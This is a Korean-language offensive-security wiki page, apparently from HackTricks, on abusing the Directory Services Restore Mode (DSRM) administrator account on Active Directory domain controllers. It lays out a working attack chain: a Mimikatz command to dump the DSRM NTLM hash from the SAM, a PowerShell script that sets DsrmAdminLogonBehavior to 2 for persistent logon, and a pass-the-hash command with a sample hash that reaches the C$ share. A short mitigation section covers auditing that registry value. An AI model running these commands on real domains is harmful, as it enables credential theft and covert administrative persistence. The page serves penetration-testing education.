# <span class="translation-source-anchor" id="dsrm-credentials"></span>DSRM 자격 증명

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>기본 정보

모든 도메인 컨트롤러에는 디렉터리 서비스 복원 모드(DSRM) 관리자 계정이 있습니다. 이 계정의 암호는 도메인 컨트롤러를 승격하는 동안 설정되며 Active Directory 도메인 계정과는 별개입니다.<sup>[[1]](#references)</sup>

도메인 컨트롤러에 대한 관리자 권한을 가진 공격자는 로컬 SAM 데이터베이스를 덤프하고 DSRM 관리자 NTLM 해시를 가져올 수 있습니다. 다음 Mimikatz 명령은 이 작업을 수행합니다.<sup>[[2]](#references)</sup>

```powershell
Invoke-Mimikatz -Command '"token::elevate" "lsadump::sam"'
```

기본적으로 DSRM 계정은 복원 모드에서 사용하도록 만들어졌습니다. `DsrmAdminLogonBehavior`를 `2`로 설정하면 도메인 컨트롤러가 정상적으로 실행되는 동안 이 로컬 계정으로 인증할 수 있습니다. 값을 변경하기 전에 확인하세요.<sup>[[2]](#references)[[3]](#references)</sup>

```powershell
$lsaPath = 'HKLM:\SYSTEM\CurrentControlSet\Control\Lsa'
$current = Get-ItemProperty -Path $lsaPath -Name DsrmAdminLogonBehavior -ErrorAction SilentlyContinue

if ($null -eq $current) {
    New-ItemProperty -Path $lsaPath -Name DsrmAdminLogonBehavior -Value 2 -PropertyType DWORD
} else {
    Set-ItemProperty -Path $lsaPath -Name DsrmAdminLogonBehavior -Value 2
}
```

이후 복구한 해시를 패스더해시 세션에 사용해 관리용 `C$` 공유와 같은 리소스에 액세스할 수 있습니다. 이 로컬 계정의 경우 도메인 컨트롤러의 컴퓨터 이름을 `/domain` 값으로 사용하세요.<sup>[[3]](#references)</sup>

```powershell
sekurlsa::pth /domain:dc-host-name /user:Administrator /ntlm:b629ad5753f4c441e3af31c97fad8973 /run:powershell.exe
# In the new PowerShell process, access C$ over NTLM.
ls \\dc-host-name\C$
```

## <span class="translation-source-anchor" id="mitigation"></span>완화

- `HKLM:\System\CurrentControlSet\Control\Lsa\DsrmAdminLogonBehavior`에 대한 변경 내용을 감사하세요. 키의 SACL이 **값 설정** 작업을 감사하도록 구성되어 있으면 보안 이벤트 4657에 레지스트리 값 수정이 기록됩니다.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft: 디렉터리 서비스 복원 모드 관리자 암호 재설정](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/reset-directory-services-restore-mode-admin-pwd)
- [2] [ADSecurity: 은밀한 Active Directory 지속성 #11 — 디렉터리 서비스 복원 모드](https://adsecurity.org/?p=1714)
- [3] [ADSecurity: 은밀한 Active Directory 지속성 #13 — DSRM 지속성 v2](https://adsecurity.org/?p=1785)
- [4] [Microsoft: 이벤트 4657 — 레지스트리 값이 수정됨](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4657)

{{#include ../../banners/hacktricks-training.md}}
